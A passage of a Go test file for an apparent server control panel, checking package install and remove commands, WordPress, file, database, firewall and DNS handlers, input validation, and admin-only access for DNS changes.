		calls = append(calls, packageExecCall{Name: name, Args: append([]string(nil), args...)})
		mu.Unlock()
		mode := "ok"
		if fail[name] {
			mode = "fail"
		}
		cmdArgs := []string{"-test.run=TestPackageExecHelperProcess", "--", "--package-exec-helper", mode, name}
		cmdArgs = append(cmdArgs, args...)
		cmd := exec.Command(os.Args[0], cmdArgs...)
		cmd.Env = os.Environ()
		return cmd
	})
	t.Cleanup(restore)
	return &calls
}

func waitPackageTask(t *testing.T, s *Server, id string) string {
	t.Helper()
	deadline := time.Now().Add(10 * time.Second)
	for time.Now().Before(deadline) {
		task := s.taskMgr.Get(id)
		if task != nil && task.Status != "queued" && task.Status != "running" {
			return string(task.Status)
		}
		time.Sleep(10 * time.Millisecond)
	}
	task := s.taskMgr.Get(id)
	if task == nil {
		t.Fatalf("task %q not found", id)
	}
	t.Fatalf("task %q still %s", id, task.Status)
	return ""
}

func packageInstallRequest(t *testing.T, s *Server, body string) (int, map[string]string) {
	t.Helper()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/packages/install", strings.NewReader(body)))
	s.handlePackageInstall(rec, req)
	var result map[string]string
	if rec.Body.Len() > 0 {
		_ = json.Unmarshal(rec.Body.Bytes(), &result)
	}
	return rec.Code, result
}

func packageCallsContain(calls *[]packageExecCall, name string, argParts ...string) bool {
	for _, call := range *calls {
		if call.Name != name {
			continue
		}
		joined := strings.Join(call.Args, " ")
		matches := true
		for _, part := range argParts {
			if !strings.Contains(joined, part) {
				matches = false
				break
			}
		}
		if matches {
			return true
		}
	}
	return false
}

func TestPackageInstallRedisUsesAptPackages(t *testing.T) {
	s := testServer()
	calls := stubPackageExec(t)
	code, body := packageInstallRequest(t, s, `{"id":"redis"}`)
	if code != http.StatusOK {
		t.Fatalf("status = %d, body=%v", code, body)
	}
	if body["status"] != "installing" || body["package"] != "Redis" {
		t.Fatalf("unexpected response: %#v", body)
	}
	if status := waitPackageTask(t, s, body["task_id"]); status != "done" {
		t.Fatalf("task status = %s, want done", status)
	}
	if !packageCallsContain(calls, "apt", "install -y redis-server redis-tools") {
		t.Fatalf("redis install did not use apt package set: %#v", *calls)
	}
}

func TestPackageRemoveMemcachedStopsAndPurges(t *testing.T) {
	s := testServer()
	calls := stubPackageExec(t)
	code, body := packageInstallRequest(t, s, `{"id":"memcached","action":"remove"}`)
	if code != http.StatusOK {
		t.Fatalf("status = %d, body=%v", code, body)
	}
	if status := waitPackageTask(t, s, body["task_id"]); status != "done" {
		t.Fatalf("task status = %s, want done", status)
	}
	if !packageCallsContain(calls, "systemctl", "stop memcached") {
		t.Fatalf("memcached remove did not stop service: %#v", *calls)
	}
	if !packageCallsContain(calls, "apt", "remove -y --purge memcached libmemcached-tools") {
		t.Fatalf("memcached remove did not purge apt packages: %#v", *calls)
	}
}

func TestPackageInstallNodeUsesNodeSourceScript(t *testing.T) {
	s := testServer()
	calls := stubPackageExec(t)
	code, body := packageInstallRequest(t, s, `{"id":"nodejs"}`)
	if code != http.StatusOK {
		t.Fatalf("status = %d, body=%v", code, body)
	}
	if status := waitPackageTask(t, s, body["task_id"]); status != "done" {
		t.Fatalf("task status = %s, want done", status)
	}
	if !packageCallsContain(calls, "bash", "deb.nodesource.com/setup_lts.x") {
		t.Fatalf("node install did not use NodeSource script: %#v", *calls)
	}
}

func TestPackageInstallDockerComposeUsesRepairScript(t *testing.T) {
	s := testServer()
	calls := stubPackageExec(t)
	code, body := packageInstallRequest(t, s, `{"id":"docker-compose"}`)
	if code != http.StatusOK {
		t.Fatalf("status = %d, body=%v", code, body)
	}
	if status := waitPackageTask(t, s, body["task_id"]); status != "done" {
		t.Fatalf("task status = %s, want done", status)
	}
	if !packageCallsContain(calls, "bash", "apt-get update", "docker.io", "docker-compose-plugin ||", "docker-compose-v2 ||") {
		t.Fatalf("docker compose install did not use repair script: %#v", *calls)
	}
}

// apt succeeded, but the Compose it installed did not start (Ubuntu 24.04 with
// the legacy package): the task said "done".
func TestPackageInstallDockerComposeFailsWhenComposeDoesNotRun(t *testing.T) {
	s := testServer()
	stubPackageExec(t, "docker", "docker-compose")
	code, body := packageInstallRequest(t, s, `{"id":"docker-compose"}`)
	if code != http.StatusOK {
		t.Fatalf("status = %d, body=%v", code, body)
	}
	if status := waitPackageTask(t, s, body["task_id"]); status != "error" {
		t.Fatalf("task status = %s, want error", status)
	}
}

func TestPackageInstallAndRemoveWPCLIUseSpecialCommands(t *testing.T) {
	s := testServer()
	calls := stubPackageExec(t)
	code, body := packageInstallRequest(t, s, `{"id":"wp-cli"}`)
	if code != http.StatusOK {
		t.Fatalf("install status = %d, body=%v", code, body)
	}
	if status := waitPackageTask(t, s, body["task_id"]); status != "done" {
		t.Fatalf("install task status = %s, want done", status)
	}
	if !packageCallsContain(calls, "bash", "wp-cli.phar") {
		t.Fatalf("wp-cli install did not use phar download: %#v", *calls)
	}

	code, body = packageInstallRequest(t, s, `{"id":"wp-cli","action":"remove"}`)
	if code != http.StatusOK {
		t.Fatalf("remove status = %d, body=%v", code, body)
	}
	if status := waitPackageTask(t, s, body["task_id"]); status != "done" {
		t.Fatalf("remove task status = %s, want done", status)
	}
	if !packageCallsContain(calls, "rm", "-f /usr/local/bin/wp") {
		t.Fatalf("wp-cli remove did not unlink binary: %#v", *calls)
	}
}

func TestPackageInstallAlreadyRunning(t *testing.T) {
	s := testServer()
	s.taskMgr.Submit("package", "Long package", "install", func(appendOutput func(string)) error {
		time.Sleep(300 * time.Millisecond)
		return nil
	})
	time.Sleep(20 * time.Millisecond)
	code, _ := packageInstallRequest(t, s, `{"id":"redis"}`)
	if code != http.StatusConflict {
		t.Fatalf("status = %d, want 409", code)
	}
}

func TestPackageRemoveNoRemovalMethod(t *testing.T) {
	orig := knownPackages
	knownPackages = append(knownPackages, knownPkg{
		id:        "test-no-remove",
		name:      "No Remove",
		category:  "Runtime",
		canRemove: true,
	})
	t.Cleanup(func() { knownPackages = orig })

	s := testServer()
	code, _ := packageInstallRequest(t, s, `{"id":"test-no-remove","action":"remove"}`)
	if code != http.StatusBadRequest {
		t.Fatalf("status = %d, want 400", code)
	}
}

func TestPackageInstallNoInstallMethodMarksTaskError(t *testing.T) {
	orig := knownPackages
	knownPackages = append(knownPackages, knownPkg{
		id:        "test-no-install",
		name:      "No Install",
		category:  "Runtime",
		canRemove: true,
	})
	t.Cleanup(func() { knownPackages = orig })

	s := testServer()
	code, body := packageInstallRequest(t, s, `{"id":"test-no-install"}`)
	if code != http.StatusOK {
		t.Fatalf("status = %d, body=%v", code, body)
	}
	if status := waitPackageTask(t, s, body["task_id"]); status != "error" {
		t.Fatalf("task status = %s, want error", status)
	}
	task := s.taskMgr.Get(body["task_id"])
	if task == nil || !strings.Contains(task.Error, "no install method") {
		t.Fatalf("task error = %#v", task)
	}
}

func TestPackageInstallCommandFailureMarksTaskError(t *testing.T) {
	s := testServer()
	stubPackageExec(t, "apt")
	code, body := packageInstallRequest(t, s, `{"id":"redis"}`)
	if code != http.StatusOK {
		t.Fatalf("status = %d, body=%v", code, body)
	}
	if status := waitPackageTask(t, s, body["task_id"]); status != "error" {
		t.Fatalf("task status = %s, want error", status)
	}
	task := s.taskMgr.Get(body["task_id"])
	if task == nil || !strings.Contains(task.Error, "exit status") {
		t.Fatalf("task error = %#v", task)
	}
}

// =============================================================================
// Migrate and Clone handlers
// =============================================================================

func TestMigrateBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleMigrate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/migrate", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestMigrateMissingFields(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/migrate", strings.NewReader(`{"source_host":"old.com"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleMigrate(rec, withAdminContext(req))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestMigrateDomainNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/migrate", strings.NewReader(`{"source_host":"old.com","domain":"nonexistent.com"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleMigrate(rec, withAdminContext(req))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestCloneBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleClone(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/clone", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestCloneMissingFields(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/clone", strings.NewReader(`{"source_domain":"old.com"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleClone(rec, withAdminContext(req))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestCloneSourceNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/clone", strings.NewReader(`{"source_domain":"nonexistent.com","target_domain":"clone.com"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleClone(rec, withAdminContext(req))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// Notify test handler
// =============================================================================

func TestNotifyTestBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleNotifyTest(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/notify/test", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// WordPress handlers (more coverage)
// =============================================================================

func TestWPSitesEndpoint(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleWPSites(rec, httptest.NewRequest("GET", "/api/v1/wordpress/sites", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestWPUpdateCoreDomainNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/nonexistent.com/update-core", nil)
	req.SetPathValue("domain", "nonexistent.com")
	s.handleWPUpdateCore(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestWPUpdatePluginsDomainNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/nonexistent.com/update-plugins", nil)
	req.SetPathValue("domain", "nonexistent.com")
	s.handleWPUpdatePlugins(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestWPPluginActionDomainNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/nonexistent.com/plugin/activate/akismet", nil)
	req.SetPathValue("domain", "nonexistent.com")
	req.SetPathValue("action", "activate")
	req.SetPathValue("plugin", "akismet")
	s.handleWPPluginAction(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestWPPluginActionInvalidAction(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/example.com/plugin/badaction/akismet", nil)
	req.SetPathValue("domain", "example.com")
	req.SetPathValue("action", "badaction")
	req.SetPathValue("plugin", "akismet")
	s.handleWPPluginAction(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestWPFixPermissionsDomainNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/nonexistent.com/fix-permissions", nil)
	req.SetPathValue("domain", "nonexistent.com")
	s.handleWPFixPermissions(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestWPReinstallDomainNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/nonexistent.com/reinstall", nil)
	req.SetPathValue("domain", "nonexistent.com")
	s.handleWPReinstall(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestWPReinstallNotWP(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/example.com/reinstall", nil)
	req.SetPathValue("domain", "example.com")
	s.handleWPReinstall(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestWPToggleDebugDomainNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/nonexistent.com/debug", strings.NewReader(`{"enable":true}`))
	req.SetPathValue("domain", "nonexistent.com")
	s.handleWPToggleDebug(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestWPToggleDebugNotWP(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/example.com/debug", strings.NewReader(`{"enable":true}`))
	req.SetPathValue("domain", "example.com")
	s.handleWPToggleDebug(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestWPToggleDebugBadJSON(t *testing.T) {
	s, _ := testServerWithRoot(t)
	// Create wp-config.php to make it look like WP
	root := s.config.Domains[0].Root
	os.WriteFile(filepath.Join(root, "wp-config.php"), []byte("<?php"), 0644)
	os.MkdirAll(filepath.Join(root, "wp-includes"), 0755)
	os.MkdirAll(filepath.Join(root, "wp-admin"), 0755)

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/wordpress/sites/example.com/debug", strings.NewReader("not json"))
	req.SetPathValue("domain", "example.com")
	s.handleWPToggleDebug(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestWPErrorLogDomainNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/wordpress/sites/nonexistent.com/error-log", nil)
	req.SetPathValue("domain", "nonexistent.com")
	s.handleWPErrorLog(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestWPErrorLogNoFile(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/wordpress/sites/example.com/error-log", nil)
	req.SetPathValue("domain", "example.com")
	s.handleWPErrorLog(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["log"] != "" {
		t.Error("log should be empty")
	}
}

func TestWPErrorLogWithFile(t *testing.T) {
	s, root := testServerWithRoot(t)
	logDir := filepath.Join(root, "wp-content")
	os.MkdirAll(logDir, 0755)
	os.WriteFile(filepath.Join(logDir, "debug.log"), []byte("test error log content"), 0644)

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/wordpress/sites/example.com/error-log", nil)
	req.SetPathValue("domain", "example.com")
	s.handleWPErrorLog(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["log"] != "test error log content" {
		t.Errorf("log = %v", body["log"])
	}
}

// =============================================================================
// File manager handlers (more coverage)
// =============================================================================

func TestFileListWithDomain(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/files/example.com/list", nil)
	req.SetPathValue("domain", "example.com")
	s.handleFileList(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, body: %s", rec.Code, rec.Body.String())
	}
}

func TestFileReadNotFound(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/files/example.com/read?path=nonexistent.txt", nil)
	req.SetPathValue("domain", "example.com")
	s.handleFileRead(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestFileReadNoDomain(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/files/nonexistent.com/read?path=test", nil)
	req.SetPathValue("domain", "nonexistent.com")
	s.handleFileRead(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestFileWriteNoDomain(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/files/nonexistent.com/write", strings.NewReader(`{"path":"test.txt","content":"hello"}`))
	req.SetPathValue("domain", "nonexistent.com")
	s.handleFileWrite(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestFileWriteBadJSON(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/files/example.com/write", strings.NewReader("not json"))
	req.SetPathValue("domain", "example.com")
	s.handleFileWrite(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestFileWriteSuccess(t *testing.T) {
	s, root := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/files/example.com/write", strings.NewReader(`{"path":"hello.txt","content":"world"}`))
	req.SetPathValue("domain", "example.com")
	s.handleFileWrite(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, body: %s", rec.Code, rec.Body.String())
	}
	data, _ := os.ReadFile(filepath.Join(root, "hello.txt"))
	if string(data) != "world" {
		t.Errorf("file content = %q", string(data))
	}
}

func TestFileDeleteNoDomain(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/files/nonexistent.com/delete?path=test", nil)
	req.SetPathValue("domain", "nonexistent.com")
	s.handleFileDelete(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestFileMkdirNoDomain(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/files/nonexistent.com/mkdir", strings.NewReader(`{"path":"newdir"}`))
	req.SetPathValue("domain", "nonexistent.com")
	s.handleFileMkdir(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestFileMkdirBadJSON(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/files/example.com/mkdir", strings.NewReader("not json"))
	req.SetPathValue("domain", "example.com")
	s.handleFileMkdir(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestFileMkdirSuccess(t *testing.T) {
	s, root := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/files/example.com/mkdir", strings.NewReader(`{"path":"newdir"}`))
	req.SetPathValue("domain", "example.com")
	s.handleFileMkdir(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	info, err := os.Stat(filepath.Join(root, "newdir"))
	if err != nil || !info.IsDir() {
		t.Error("directory should have been created")
	}
}

func TestFileUploadNoDomain(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/files/nonexistent.com/upload", strings.NewReader(""))
	req.SetPathValue("domain", "nonexistent.com")
	s.handleFileUpload(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestDiskUsageSuccess(t *testing.T) {
	s, _ := testServerWithRoot(t)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/files/example.com/disk-usage", nil)
	req.SetPathValue("domain", "example.com")
	s.handleDiskUsage(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// Cron handlers
// =============================================================================

func TestCronDeleteBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleCronDelete(rec, withAdminContext(httptest.NewRequest("DELETE", "/api/v1/cron", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// Firewall handlers
// =============================================================================

func TestFirewallDenyMissingPort(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleFirewallDeny(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/firewall/deny", strings.NewReader(`{}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestFirewallDenyBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleFirewallDeny(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/firewall/deny", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestFirewallDeleteInvalidNumber(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/firewall/abc", nil)
	req.SetPathValue("number", "abc")
	s.handleFirewallDelete(rec, withAdminContext(req))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestFirewallDeleteZero(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/firewall/0", nil)
	req.SetPathValue("number", "0")
	s.handleFirewallDelete(rec, withAdminContext(req))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestFirewallAllowBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleFirewallAllow(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/firewall/allow", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// SSH key handlers
// =============================================================================

func TestSSHKeyDeleteBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/users/test.com/ssh-keys", strings.NewReader("not json"))
	req.SetPathValue("domain", "test.com")
	s.handleSSHKeyDelete(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestSSHKeyAddBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/users/test.com/ssh-keys", strings.NewReader("not json"))
	req.SetPathValue("domain", "test.com")
	s.handleSSHKeyAdd(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// Database handlers
// =============================================================================

func TestDBStatusEndpoint(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDBStatus(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/database/status", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestDBListEndpoint(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDBList(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/database/list", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestDBCreateBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDBCreate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/database/create", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestDBCreateMissingName(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDBCreate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/database/create", strings.NewReader(`{"user":"test"}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestDBChangePasswordBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDBChangePassword(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/database/users/password", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestDBChangePasswordMissingFields(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDBChangePassword(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/database/users/password", strings.NewReader(`{"user":"root"}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestDBDiagnose(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDBDiagnose(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/database/diagnose", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestDBImportBadBody(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	// DBImport reads body and passes to database.ImportDatabase which will fail
	req := httptest.NewRequest("POST", "/api/v1/database/testdb/import", strings.NewReader("SQL DATA"))
	req.SetPathValue("name", "testdb")
	s.handleDBImport(rec, withAdminContext(req))
	// Will fail because MySQL is not running, but should not panic
	if rec.Code != 500 {
		t.Errorf("status = %d, want 500", rec.Code)
	}
}

// =============================================================================
// DNS check handler
// =============================================================================

func TestDNSCheckEmptyDomain(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/dns/", nil)
	req.SetPathValue("domain", "")
	s.handleDNSCheck(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestDNSCheckValid(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/dns/example.com", nil)
	req.SetPathValue("domain", "example.com")
	s.handleDNSCheck(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// DNS record handlers (no provider configured)
// =============================================================================

func TestDNSRecordsNoProvider(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/dns/example.com/records", nil)
	req.SetPathValue("domain", "example.com")
	s.handleDNSRecords(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestDNSRecordCreateNoProvider(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/dns/example.com/records", strings.NewReader(`{"type":"A","name":"@","content":"1.2.3.4"}`)))
	req.SetPathValue("domain", "example.com")
	s.handleDNSRecordCreate(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestDNSRecordUpdateNoProvider(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("PUT", "/api/v1/dns/example.com/records/123", strings.NewReader(`{"type":"A","name":"@","content":"1.2.3.4"}`)))
	req.SetPathValue("domain", "example.com")
	req.SetPathValue("id", "123")
	s.handleDNSRecordUpdate(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestDNSRecordDeleteNoProvider(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("DELETE", "/api/v1/dns/example.com/records/123", nil))
	req.SetPathValue("domain", "example.com")
	req.SetPathValue("id", "123")
	s.handleDNSRecordDelete(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestDNSSyncNoProvider(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/dns/example.com/sync", nil))
	req.SetPathValue("domain", "example.com")
	s.handleDNSSync(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

// DNS mutating handlers must require admin role (H7 fix).
// A reseller/user with domain access must still be denied because DNS
// operations use server-level provider credentials (zone-wide scope).
func TestDNSMutatingHandlersRequireAdmin(t *testing.T) {
	s := testServer()
	cases := []struct {
		name string
		fn   func(w http.ResponseWriter, r *http.Request)
		req  *http.Request
	}{
		{"create", s.handleDNSRecordCreate, httptest.NewRequest("POST", "/api/v1/dns/example.com/records", strings.NewReader(`{}`))},
		{"update", s.handleDNSRecordUpdate, httptest.NewRequest("PUT", "/api/v1/dns/example.com/records/1", strings.NewReader(`{}`))},
		{"delete", s.handleDNSRecordDelete, httptest.NewRequest("DELETE", "/api/v1/dns/example.com/records/1", nil)},
		{"sync", s.handleDNSSync, httptest.NewRequest("POST", "/api/v1/dns/example.com/sync", nil)},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			rec := httptest.NewRecorder()
			req := withResellerContext(tc.req)
			req.SetPathValue("domain", "example.com")
			req.SetPathValue("id", "1")
			tc.fn(rec, req)
			if rec.Code != 403 {
				t.Errorf("%s: status = %d, want 403 (reseller denied)", tc.name, rec.Code)
			}
		})
	}
}

// =============================================================================
// Services handlers
// =============================================================================

func TestServicesListEndpoint(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
